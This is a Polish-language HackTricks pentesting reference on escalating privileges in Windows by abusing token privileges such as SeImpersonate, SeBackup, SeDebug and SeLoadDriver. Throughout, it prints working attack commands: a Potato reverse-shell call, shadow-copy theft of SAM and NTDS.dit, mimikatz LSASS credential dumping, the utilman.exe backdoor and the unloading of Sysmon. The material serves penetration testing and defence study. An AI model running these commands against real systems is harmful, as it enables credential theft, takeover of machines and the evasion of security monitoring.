# <span class="translation-source-anchor" id="abusing-tokens"></span>Nadużywanie tokenów

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Tokeny

Jeśli **nie wiesz, czym są tokeny dostępu systemu Windows** , przeczytaj tę stronę przed kontynuowaniem:


{{#ref}}
access-tokens.md
{{#endref}}

**Możesz być w stanie eskalować uprawnienia, nadużywając tokenów, które już posiadasz.**

### SeImpersonatePrivilege

To uprawnienie pozwala procesowi podszyć się (ale nie utworzyć) pod token, jeśli może uzyskać uchwyt do tego tokenu. Uprzywilejowany token można uzyskać z usługi systemu Windows (DCOM), nakłaniając ją do przeprowadzenia uwierzytelniania NTLM wobec exploita, co następnie umożliwia uruchomienie procesu z uprawnieniami SYSTEM.<sup>[[2]](#references)</sup> Ten mechanizm można wykorzystać za pomocą narzędzi takich jak [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (które wymaga wyłączenia WinRM), [SweetPotato](https://github.com/CCob/SweetPotato) i [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Lokalna aplikacja internetowa dostępna wyłącznie przez loopback może stanowić osobną wskazówkę do wymuszenia uwierzytelniania, jeśli lokalny użytkownik może uzyskać dostęp do uwierzytelnionego punktu końcowego, który wysyła żądanie do adresu URL wskazanego przez wywołującego, używając tożsamości o wyższych uprawnieniach. Sprawdź autoryzację punktu końcowego i ograniczenia dotyczące adresów URL, rzeczywistą tożsamość klienta wykonującego żądanie wychodzące oraz sposób jego uwierzytelniania, a także to, czy klient może połączyć się z odbiornikiem kontrolowanym przez użytkownika o niższych uprawnieniach. Samo włączone uprawnienie `SeImpersonatePrivilege`, nasłuchująca usługa IIS ani parametr pobierający adres URL nie potwierdzają istnienia uprzywilejowanego tokenu ani ścieżki eskalacji. Przeprowadzaj tę analizę pasywnie; nie wysyłaj żądań wymuszających uwierzytelnianie podczas enumeracji. Zobacz dokumentację firmy Microsoft dotyczącą [podszywania się pod klienta](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) i [tożsamości puli aplikacji IIS](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Współczesne wskazówki dla operatorów:

- **JuicyPotato to przestarzałe narzędzie**: w systemie Windows 10 1809+ / Server 2019+ preferuj **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, lub **PrintSpoofer** , w zależności od tego, która powierzchnia RPC/COM jest nadal dostępna.
- Jeśli przejęta przez Ciebie usługa działa jako **`LOCAL SERVICE`** lub **`NETWORK SERVICE`** , a `whoami /priv` pokazuje **filtrowany token** bez `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, najpierw odzyskaj **domyślny zestaw uprawnień** konta (na przykład za pomocą **FullPowers**), a następnie ponów próbę z narzędziami z rodziny Potato.<sup>[[3]](#references)</sup>
- Niektóre nowsze forki są wygodniejsze dla operatorów niż oryginalne narzędzia. Na przykład **SigmaPotato** umożliwia wykonywanie kodu przez refleksję i w pamięci oraz obsługuje nowsze wersje systemu Windows, natomiast **PrintNotifyPotato** nadużywa usługi COM PrintNotify i często przydaje się, gdy klasyczna ścieżka Spoolera jest wyłączona.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Jest bardzo podobne do **SeImpersonatePrivilege** i wykorzystuje **tę samą metodę** , aby uzyskać uprzywilejowany token.\
To uprawnienie pozwala następnie **przypisać token podstawowy** nowemu lub wstrzymanemu procesowi. Za pomocą uprzywilejowanego tokenu impersonacji można utworzyć token podstawowy (DuplicateTokenEx).\
Mając token, możesz utworzyć **nowy proces** za pomocą „CreateProcessAsUser” albo utworzyć proces w stanie wstrzymania i **ustawić token** (zazwyczaj nie można zmodyfikować tokenu podstawowego działającego procesu).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Po włączeniu tego tokenu możesz użyć **KERB_S4U_LOGON** , aby uzyskać **token personifikacji** dla dowolnego innego użytkownika bez znajomości jego poświadczeń, **dodać dowolną grupę** (administratorów) do tokenu, ustawić **poziom integralności** tokenu na „**średni**” i przypisać ten token do **bieżącego wątku** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Dzięki temu uprawnieniu system przyznaje **pełny dostęp do odczytu** dowolnego pliku (ograniczony do operacji odczytu). Uprawnienie to służy do **odczytywania z rejestru skrótów haseł lokalnych kont administratora** . Następnie można użyć narzędzi takich jak „**psexec**” lub „**wmiexec**” wraz ze skrótem (technika Pass-the-Hash). Technika ta nie działa jednak w dwóch przypadkach: gdy konto lokalnego administratora jest wyłączone lub gdy obowiązuje zasada odbierająca uprawnienia administracyjne lokalnym administratorom łączącym się zdalnie.<sup>[[2]](#references)</sup>\
W praktyce najbardziej niezawodny wbudowany sposób postępowania to zwykle **VSS + `robocopy /b`**: utwórz/udostępnij kopię w tle, a następnie skopiuj pliki `SAM`/`SYSTEM` lub `NTDS.dit` w **trybie kopii zapasowej**, co omija listy ACL plików.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Możesz **nadużyć tego uprawnienia** , korzystając z:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- obserwując **IppSec** w [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Lub, jak wyjaśniono w sekcji **eskalowanie uprawnień za pomocą operatorów kopii zapasowych** w:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

To uprawnienie zapewnia **prawo zapisu** do dowolnego pliku systemowego, niezależnie od listy kontroli dostępu (ACL) tego pliku. Otwiera to wiele możliwości eskalacji uprawnień, w tym **modyfikowanie usług**, przeprowadzanie ataków DLL Hijacking i ustawianie **debuggerów** za pomocą opcji Image File Execution Options, a także stosowanie wielu innych technik.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege to potężne uprawnienie, szczególnie przydatne, gdy użytkownik może personifikować tokeny, ale także wtedy, gdy nie ma uprawnienia SeImpersonatePrivilege. Możliwość ta zależy od tego, czy można personifikować token reprezentujący tego samego użytkownika, którego poziom integralności nie przekracza poziomu integralności bieżącego procesu.<sup>[[2]](#references)</sup>

**Najważniejsze informacje:**

- **Personifikacja bez SeImpersonatePrivilege:** W określonych warunkach można wykorzystać SeCreateTokenPrivilege do eskalacji uprawnień (EoP) poprzez personifikowanie tokenów.
- **Warunki personifikacji tokenu:** Aby personifikacja się powiodła, token docelowy musi należeć do tego samego użytkownika, a jego poziom integralności musi być równy poziomowi integralności procesu podejmującego próbę personifikacji lub od niego niższy.
- **Tworzenie i modyfikowanie tokenów personifikacji:** Użytkownicy mogą utworzyć token personifikacji i rozszerzyć jego możliwości, dodając SID uprzywilejowanej grupy (identyfikator zabezpieczeń).

### SeLoadDriverPrivilege

To uprawnienie pozwala procesowi **ładować i wyładowywać sterowniki urządzeń** poprzez utworzenie wpisu rejestru z określonymi wartościami `ImagePath` i `Type`. Ponieważ bezpośredni dostęp do zapisu w `HKLM` (HKEY_LOCAL_MACHINE) jest ograniczony, można zamiast tego użyć `HKCU` (HKEY_CURRENT_USER). Wymagana jest jednak określona ścieżka, aby jądro rozpoznało wpis `HKCU` jako konfigurację sterownika.<sup>[[2]](#references)</sup>

Współczesne zastosowania ofensywne zwykle polegają na **BYOVD** (wykorzystaniu własnego podatnego sterownika): załadowaniu **podpisanego, ale podatnego** sterownika jądra, a następnie użyciu jego IOCTL-i do wyłączenia zabezpieczeń lub uzyskania możliwości wykonywania kodu w jądrze. Pamiętaj, że w nowszych kompilacjach systemów Windows 11/Server **lista blokowanych podatnych sterowników firmy Microsoft** i/lub **HVCI/Integralność pamięci** często unieszkodliwiają starsze, publicznie znane łańcuchy ataków, dlatego klasyczne przykłady w stylu `szkg64.sys` nie są już niezawodne w każdym przypadku.

Ta ścieżka to `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, gdzie `<RID>` jest identyfikatorem względnym bieżącego użytkownika. W `HKCU` należy utworzyć całą tę ścieżkę i ustawić dwie wartości:<sup>[[2]](#references)</sup>

- `ImagePath`, czyli ścieżkę do pliku binarnego, który ma zostać wykonany
- `Type` o wartości `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Wykonaj następujące kroki:**

1. Użyj `HKCU` zamiast `HKLM` ze względu na ograniczony dostęp do zapisu.
2. Utwórz ścieżkę `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` w `HKCU`, gdzie `<RID>` oznacza identyfikator względny bieżącego użytkownika.
3. Ustaw `ImagePath` na ścieżkę uruchomienia pliku binarnego.
4. Ustaw `Type` na `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Więcej sposobów nadużywania tego uprawnienia znajdziesz na [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Działa to podobnie do **SeRestorePrivilege**. Jego podstawową funkcją jest umożliwienie procesowi **przejęcia własności obiektu**, z pominięciem wymogu uzyskania jawnych uprawnień dostępu uznaniowego poprzez przyznanie praw dostępu WRITE_OWNER. Proces polega najpierw na przejęciu własności klucza rejestru, który ma być modyfikowany, a następnie na zmianie listy DACL, aby umożliwić zapis.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

To uprawnienie pozwala **debugować inne procesy**, w tym odczytywać i zapisywać dane w pamięci. Dzięki niemu można stosować różne strategie wstrzykiwania kodu do pamięci, które pozwalają ominąć większość rozwiązań antywirusowych i systemów zapobiegania włamaniom na hostach.<sup>[[2]](#references)</sup>

We współczesnych wersjach systemu Windows pamiętaj, że `SeDebugPrivilege` zwykle wystarcza do otwierania **niechronionych procesów SYSTEM** i duplikowania ich tokenów, ale **nie** gwarantuje dostępu do **LSASS**. Jeśli włączono **RunAsPPL / ochronę LSA** , niechronione procesy nie mogą odczytywać pamięci LSASS ani wstrzykiwać do niego kodu, nawet jeśli dostępne jest `SeDebugPrivilege`. W takim przypadku przejmij token z innego, nieobjętego ochroną PPL procesu SYSTEM albo połącz tę metodę z obejściem PPL/BYOVD, zamiast zakładać, że zadziała `procdump`. Pełny przykład kopiowania tokenu z użyciem `SeDebugPrivilege` + `SeImpersonatePrivilege` znajdziesz na [tej stronie](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Zrzut pamięci

Do **zapisania zrzutu pamięci procesu** możesz użyć [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) z pakietu [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite). W szczególności może to dotyczyć procesu **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** , który odpowiada za przechowywanie poświadczeń użytkownika po jego pomyślnym zalogowaniu się do systemu.

Następnie możesz wczytać ten zrzut w mimikatz, aby uzyskać hasła:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Wcześniej zapisany, czytelny zrzut LSASS może być dostępny, nawet jeśli bieżące konto nie ma uprawnień do przechwycenia aktywnego, chronionego procesu. Traktuj plik zrzutu lub archiwum o podobnej nazwie wyłącznie jako wskazówkę: sprawdź dostęp i zawartość, a następnie oceń, czy odzyskane poświadczenia są nadal ważne i zapewniają kontekst o wyższych uprawnieniach. Sama nazwa pliku nie dowodzi, że archiwum zawiera zrzut ani że poświadczenia można ponownie wykorzystać.

#### <span class="translation-source-anchor" id="rce"></span>Zdalne wykonanie kodu (RCE)

Jeśli chcesz uzyskać powłokę `NT SYSTEM`, możesz użyć:

- [**Exploit SeDebugPrivilege (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**PoC SeDebugPrivilege (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (skrypt PowerShell)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

To uprawnienie (Wykonywanie zadań związanych z konserwacją woluminów) może umożliwiać wykonywanie uprzywilejowanych operacji na woluminach, ale samo w sobie nie gwarantuje dostępu do czytelnego uchwytu woluminu surowego ani dowolnych plików. Nadal mają znaczenie listy ACL urządzeń, stan tokenu, wersja systemu Windows i żądana operacja. Dozwolona operacja kontroli woluminu może zamiast tego zmienić listy ACL systemu plików; jest to działanie modyfikujące, które może objąć cały wolumin. Na hoście urzędu certyfikacji nadużycie certyfikatu wymaga również dostępu do użytecznego materiału klucza prywatnego, a pliki chronione przez EFS nadal wymagają autoryzowanego klucza deszyfrującego lub odzyskiwania. Szczegółowe wymagania wstępne znajdziesz poniżej.<sup>[[5]](#references)</sup>

Zobacz szczegółowe techniki i środki zaradcze:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Sprawdź uprawnienia

```
whoami /priv
```

Tokeny oznaczone jako **Wyłączone** można zazwyczaj włączyć, dlatego często można nadużyć zarówno uprawnień _Włączonych_ , jak i _Wyłączonych_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Włącz wszystkie tokeny

Jeśli masz wyłączone uprawnienia, możesz użyć skryptu [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1), aby włączyć wszystkie tokeny:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Możesz też użyć **skryptu** osadzonego w tym [**wpisie**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/).

## <span class="translation-source-anchor" id="table"></span>Tabela

Pełna ściągawka dotycząca uprawnień tokenów znajduje się pod adresem [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin), a poniższe podsumowanie wymienia tylko bezpośrednie sposoby wykorzystania uprawnienia do uzyskania sesji administratora lub odczytu poufnych plików.<sup>[[1]](#references)</sup>

| Uprawnienie                  | Wpływ      | Narzędzie                    | Ścieżka wykonania                                                                                                                                                                                                                                                                                                                                     | Uwagi                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Administrator**_ | Narzędzie innej firmy          | _„Pozwoliłoby to użytkownikowi podszywać się pod tokeny i eskalować uprawnienia do poziomu systemowego NT za pomocą narzędzi takich jak potato.exe, rottenpotato.exe i juicypotato.exe”_                                                                                                                                                                                                      | Dziękuję [Aurélien Chalot](https://twitter.com/Defte_) za aktualizację. Wkrótce spróbuję przeredagować tekst, aby bardziej przypominał instrukcję.                                                                                                                                                                                         |
| **`SeBackup`**             | **Zagrożenie**  | _**Wbudowane polecenia**_ | Odczytuj poufne pliki za pomocą `robocopy /b` lub dedykowanych narzędzi do kopiowania obsługujących SeBackup.                                                                                                                                                                                                                                                                 | <p>- Doskonałe do plików `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit`, a czasami także `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` jest wygodny, ale dedykowane polecenia cmdlet/API SeBackup są często bardziej elastyczne w przypadku zablokowanych lub otwartych plików.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Administrator**_ | Narzędzie innej firmy          | Utwórz dowolny token, w tym z uprawnieniami lokalnego administratora, za pomocą `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Administrator**_ | **PowerShell**          | Zduplikuj token SYSTEM **niebędący tokenem PPL** lub zrzuć pamięć z niezabezpieczonego procesu.                                                                                                                                                                                                                                                                 | <p>Zrzucanie pamięci LSASS jest często blokowane, gdy włączone jest RunAsPPL/LSA Protection.</p><p>Skrypt można znaleźć na stronie [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Administrator**_ | Narzędzie innej firmy          | Użyj **rodziny Potato** / podszywania się pod nazwane potoki, aby uruchomić proces jako SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` itd.).                                                                                                                                                                                    | <p>Najbardziej praktyczne w przypadku kont usług, takich jak IIS APPPOOL, MSSQL, zaplanowane zadania lub dowolny kontekst, który ma już uprawnienie `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Administrator**_ | Narzędzie innej firmy          | <p>1. Załaduj podpisany, ale podatny na ataki sterownik jądra (BYOVD)<br>2. Użyj kodów IOCTL sterownika, aby uzyskać dostęp do odczytu/zapisu jądra, wyłączyć narzędzia zabezpieczające lub podnieść uprawnienia do SYSTEM<br><br>Alternatywnie uprawnienie może służyć do wyładowywania sterowników związanych z bezpieczeństwem za pomocą wbudowanego polecenia `fltMC`, np. `fltMC sysmondrv`</p>                     | <p>Starsze publiczne sterowniki, takie jak `szkg64.sys`, są coraz częściej blokowane we współczesnych systemach Windows przez listę blokowanych podatnych sterowników / HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Administrator**_ | **PowerShell**          | <p>1. Uruchom PowerShell/ISE z dostępnym uprawnieniem SeRestore.<br>2. Włącz to uprawnienie za pomocą <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Zmień nazwę utilman.exe na utilman.old<br>4. Zmień nazwę cmd.exe na utilman.exe<br>5. Zablokuj konsolę i naciśnij Win+U</p> | <p>Niektóre programy antywirusowe mogą wykryć atak.</p><p>Alternatywna metoda polega na zastąpieniu plików binarnych usług przechowywanych w „Program Files” przy użyciu tego samego uprawnienia</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Administrator**_ | _**Polecenia wbudowane**_ | <p>1. `takeown.exe /f "%windir%\system32"`<br>2. `icacls.exe "%windir%\system32" /grant "%username%":F`<br>3. Zmień nazwę cmd.exe na utilman.exe<br>4. Zablokuj konsolę i naciśnij Win+U</p>                                                                                                                                       | <p>Niektóre programy antywirusowe mogą wykryć atak.</p><p>Alternatywna metoda polega na zastąpieniu plików binarnych usług przechowywanych w „Program Files” przy użyciu tego samego uprawnienia.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Administrator**_ | Narzędzie innej firmy          | <p>Manipuluj tokenami, aby uzyskać lokalne uprawnienia administratora. Może być wymagane SeImpersonate.</p><p>Do weryfikacji.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [gtworek/Priv2Admin — ścieżki eskalacji od uprawnień systemu Windows do uprawnień administratora](https://github.com/gtworek/Priv2Admin)
- [2] [Nadużywanie uprawnień tokenów w celu lokalnej eskalacji uprawnień](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n — Oddajcie mi moje uprawnienia!, proszę?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft — Robocopy (`/b` tryb kopii zapasowej omija sprawdzanie list kontroli dostępu do plików/folderów)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft — wykonywanie zadań związanych z konserwacją woluminów (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf — HTB: Certificate (SeManageVolumePrivilege → eksfiltracja klucza CA → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
